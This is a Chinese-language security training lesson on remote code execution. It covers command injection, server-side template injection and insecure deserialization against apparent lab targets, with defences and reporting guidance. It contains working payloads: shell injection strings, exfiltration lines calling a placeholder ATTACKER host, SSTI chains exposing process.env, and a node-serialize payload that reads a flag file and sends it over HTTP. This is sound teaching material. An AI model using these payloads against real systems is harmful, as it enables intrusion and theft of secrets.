---
slug: rce
title: 命令注入、SSTI 与反序列化
order: 10
level: 3
minutes: 26
tags: RCE, 命令注入, SSTI, 反序列化, 模板引擎
summary: 远程代码执行（RCE）是影响最大的漏洞类别。本文比较命令注入、服务端模板注入与不安全反序列化三条常见路径，讲清利用思路、绕过方式与“不要 eval 用户输入”的防御原则。
---

## 三条通往 RCE 的路

| 类型 | 入口 | 本质 |
| --- | --- | --- |
| 命令注入 | 系统命令参数（ping、curl、git、ffmpeg 等） | 拼接命令交给 Shell 解析 |
| 服务端模板注入（SSTI） | 模板内容/模板表达式 | 用户输入被模板引擎当作代码求值 |
| 不安全反序列化 | Cookie、导入文件、消息队列、RPC | 反序列化过程触发攻击者控制的代码/对象 |

## 命令注入

### 基本利用

当代码执行 `exec("ping -n 1 " + host)`：

```bash
127.0.0.1 & whoami          # Windows
127.0.0.1; id               # Linux / macOS
127.0.0.1 | whoami
127.0.0.1 && whoami
$(whoami)
`whoami`
```

分隔符之外，还可以用换行（`%0a`）、参数注入（如 `curl -o` 写文件、`git --upload-pack=`）等方式。Windows 的 `&` 与 Linux 的 `;` 是最常用的回显测试符。

### 盲注与带外

如果命令输出不回显：

- 时间：`; sleep 5`、`& ping -n 6 127.0.0.1`。
- 外带：`; curl http://ATTACKER/$(whoami)`、DNS 查询（`nslookup $(id).ATTACKER`）。
- 写文件到 Web 可访问目录：`; echo test > /var/www/html/out.txt`。

### 防御

- 尽量不调用 Shell；使用 `execFile` / `spawn` 并传入参数数组（`spawn('ping', ['-c', '1', host])`）。
- 对参数做白名单与格式校验（如只允许 IP/域名）；不要用黑名单过滤 `& ; |`。
- 使用最小权限运行服务；容器化与只读文件系统降低影响。
- 命令日志与出站网络监控。

断界 `command-injection`：`/api/ops/ping?host=` 直接拼接 ping 命令。Windows 下 payload 为 `127.0.0.1 & type labs\target\lab-secret\cmd-flag.txt`，Linux 下用 `; cat labs/target/lab-secret/cmd-flag.txt`。

## 服务端模板注入（SSTI）

当应用把用户输入当作模板内容：

```js
render("Hello " + req.query.name); // render 会解析 {{ ... }}
```

用户输入 `{{7*7}}` 会被求值为 `49`。不同引擎语法不同：

| 引擎 | 探测 Payload |
| --- | --- |
| Jinja2 / Twig | `{{7*7}}`、`{{7*'7'}}` |
| Freemarker | `${7*7}` |
| Velocity | `#set($x=7*7) $x` |
| ERB | `<%= 7*7 %>` |
| Thymeleaf | `${7*7}` / `__${...}__` |
| Node 模板 | `{{7*7}}`、`{{constructor.constructor('return 7*7')()}}` |

### 从探测到利用

不同引擎的利用链差异很大。以 Node/JS 表达式为例，可以访问上下文对象与原型链：

```js
{{secrets.sstiFlag}}
{{constructor.constructor('return process')().env}}
```

Jinja2 中常见利用链会通过 `__class__.__mro__` 找到 `subprocess.Popen`；Twig 则利用 `_self` 与环境对象。真实测试中先确定引擎与版本，再选择对应公开利用链。

断界 `ssti-preview` 的渲染上下文暴露了 `name`、`user` 与 `secrets`，所以 `{{7*7}}` 证明求值后，直接 `{{secrets.sstiFlag}}` 即可。

### 防御

- 不要把用户输入作为模板内容，只作为变量值传入；模板本身应来自受控文件。
- 使用逻辑模板（Mustache 等）或沙箱引擎；禁用任意表达式求值与危险内置函数。
- 模板渲染在受限上下文中执行，不暴露 `process`、`require`、`secrets` 等对象。
- 对模板编辑功能做权限控制与代码审核。

## 不安全反序列化

序列化是把对象转成字节/字符串，反序列化是还原。如果反序列化过程会恢复“函数”或“类”，攻击者就能构造恶意数据触发代码执行。

### Node.js 的 `_$$ND_FUNC$$_`

`node-serialize` 曾允许在序列化字符串中嵌入函数：以 `_$$ND_FUNC$$_` 开头的字符串会在反序列化时被 `eval` 并调用。断界 `deserialization` 复刻了这个模式：

```json
{"profile":"_$$ND_FUNC$$_function(){const fs=require('fs');const v=fs.readFileSync('labs/target/lab-secret/deser-flag.txt','utf8');require('http').get('http://127.0.0.1:8401/api/deser/exfil?d='+encodeURIComponent(v));return {ok:true};}()"}
```

函数末尾的 `()` 让它在反序列化阶段立即执行，从而读取 flag 并外带到收件箱。

### 其他语言生态

- Java：`ObjectInputStream` 反序列化链（CommonsCollections、Spring 等 gadget），常用 ysoserial 生成。
- PHP：`unserialize()` 配合 `__destruct` / `__wakeup` 魔术方法形成 POP 链。
- Python：`pickle.loads()` 可构造 `__reduce__` 执行任意命令。
- .NET：`BinaryFormatter`、`TypeNameHandling.All` 等。

### 防御

- 不要反序列化不可信数据；更不要执行序列化数据中的函数、类名或类型信息。
- 使用纯数据格式（JSON）并显式校验字段、类型与长度；避免 `eval`、`new Function`。
- 对于必须使用原生序列化的场景，使用签名/HMAC 或白名单类型解析器，并限制类加载。
- 导入接口加认证、大小限制与沙箱；依赖库及时升级。

## RCE 验证与报告

验证 RCE 时要证明“可控执行”，而不只是“报错”。最小化原则：

- 用 `id`、`whoami`、读取固定标识文件证明执行；
- 不写入持久后门、不修改系统配置、不横向移动；
- 记录完整请求、回显/外带证据、执行时间与权限上下文；
- 报告中给出修复建议与复测方式。

完成 `command-injection`、`ssti-preview` 与 `deserialization`，并思考：如果这三个入口中任意一个被串联进真实内网，攻击者下一步会做什么？
